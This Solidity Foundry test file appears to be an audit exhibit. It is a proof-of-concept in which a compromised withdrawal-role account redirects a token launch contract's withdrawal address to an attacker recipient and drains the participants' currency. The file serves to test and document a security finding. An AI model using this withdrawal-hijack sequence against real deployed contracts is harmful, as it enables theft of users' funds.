// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_14_L09_r3 is ExhibitHarness {
    address constant RECIPIENT = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_compromised_withdrawal_role", 1);

        _measureToken(address(currency));
        _protocol(address(launch));
        _victim(user1);
        _attacker(testWithdrawalAddress);
        _attacker(RECIPIENT);

        _setupCompletedGroupWithParticipation();

        uint256 amount = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(amount, 0);

        vm.startPrank(testWithdrawalAddress);
        launch.setWithdrawalAddress(RECIPIENT);
        launch.withdraw(address(currency), amount);
        vm.stopPrank();

        assertEq(currency.balanceOf(RECIPIENT), amount, "withdrawal hijack failed");
    }

    function _setupCompletedGroupWithParticipation() private {
        _setupLaunchGroup();

        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 pay = _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount);

        vm.startPrank(user1);
        currency.approve(address(launch), pay);
        launch.participate(req, sig);
        vm.stopPrank();

        bytes32[] memory ids = new bytes32[](1);
        ids[0] = req.launchParticipationId;

        vm.prank(operator);
        launch.finalizeWinners(req.launchGroupId, ids);

        vm.prank(manager);
        launch.setLaunchGroupStatus(req.launchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
